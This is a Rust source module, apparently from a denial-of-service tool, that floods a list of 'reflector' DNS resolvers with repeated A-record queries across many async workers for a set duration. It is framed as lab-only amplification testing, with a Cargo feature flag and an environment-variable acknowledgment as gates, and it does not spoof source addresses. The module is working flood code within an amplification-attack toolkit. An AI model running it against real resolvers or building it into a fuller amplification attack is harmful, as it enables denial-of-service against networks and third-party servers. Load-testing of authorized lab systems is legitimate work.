//! Lab-only UDP “DNS query-shaped” probes to addresses from a reflector list.
//! Requires Cargo feature `amplification` and `LAB_MHDOS_AMPLIFICATION_AUTHORIZED=1`.
//! Does **not** spoof source IPs; use only against authorized lab resolvers.

use crate::error::{MhdosError, Result};
use crate::stats::FloodStats;
use std::net::SocketAddr;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;
use std::time::{Duration, Instant};
use tokio::net::UdpSocket;
use tokio::time::sleep;
use tracing::debug;

pub const ENV_AMPLIFICATION_ACK: &str = "LAB_MHDOS_AMPLIFICATION_AUTHORIZED";

pub fn require_amp_ack() -> Result<()> {
    match std::env::var(ENV_AMPLIFICATION_ACK) {
        Ok(v) if v == "1" => Ok(()),
        _ => Err(MhdosError::BadProxyLine(format!(
            "set {}=1 for amplification subcommands",
            ENV_AMPLIFICATION_ACK
        ))),
    }
}

/// Encode `qname` as DNS labels + simple A query (type 1, class 1).
pub fn build_dns_query_a(qname: &str) -> Vec<u8> {
    let mut q = Vec::with_capacity(64);
    q.extend_from_slice(&[0u8, 0u8]); // ID
    q.extend_from_slice(&[0x01, 0x00]); // flags: recursion desired
    q.extend_from_slice(&[0x00, 0x01]); // QDCOUNT
    q.extend_from_slice(&[0x00, 0x00, 0x00, 0x00, 0x00, 0x00]); // AN/NS/AR
    for label in qname.trim_matches('.').split('.') {
        let b = label.as_bytes();
        if b.len() > 63 {
            break;
        }
        q.push(b.len() as u8);
        q.extend_from_slice(b);
    }
    q.push(0);
    q.extend_from_slice(&[0x00, 0x01]); // type A
    q.extend_from_slice(&[0x00, 0x01]); // class IN
    q
}

#[derive(Debug, Clone)]
pub struct AmpDnsConfig {
    pub reflectors: Vec<SocketAddr>,
    pub workers: usize,
    pub duration: Duration,
    pub qname: String,
}

async fn amp_worker(
    reflectors: Arc<Vec<SocketAddr>>,
    qname: String,
    stats: Arc<FloodStats>,
    running: Arc<AtomicBool>,
    deadline: Instant,
) {
    let socket = match UdpSocket::bind("0.0.0.0:0").await {
        Ok(s) => s,
        Err(e) => {
            debug!(error = %e, "amp udp bind");
            return;
        }
    };
    let payload = build_dns_query_a(&qname);
    let mut i = 0usize;
    while running.load(Ordering::Relaxed) && Instant::now() < deadline {
        let t = reflectors[i % reflectors.len()];
        i = i.wrapping_add(1);
        match socket.send_to(&payload, t).await {
            Ok(n) => stats.record_send(n as u64),
            Err(e) => {
                debug!(error = %e, "amp send");
                stats.record_error();
                sleep(Duration::from_millis(20)).await;
            }
        }
    }
}

pub async fn run_amp_dns(
    cfg: AmpDnsConfig,
    stats: Arc<FloodStats>,
    running: Arc<AtomicBool>,
) -> Result<()> {
    if cfg.reflectors.is_empty() {
        return Err(MhdosError::BadProxyLine(
            "empty reflector list for amp dns".into(),
        ));
    }
    let reflectors = Arc::new(cfg.reflectors);
    let qname = cfg.qname;
    let deadline = Instant::now() + cfg.duration;
    let mut handles = Vec::new();
    for _ in 0..cfg.workers.max(1) {
        let reflectors = reflectors.clone();
        let stats = stats.clone();
        let running = running.clone();
        let q = qname.clone();
        handles.push(tokio::spawn(async move {
            amp_worker(reflectors, q, stats, running, deadline).await;
        }));
    }
    for h in handles {
        let _ = h.await;
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn dns_query_non_empty() {
        let p = build_dns_query_a("example.com");
        assert!(p.len() > 12);
    }
}
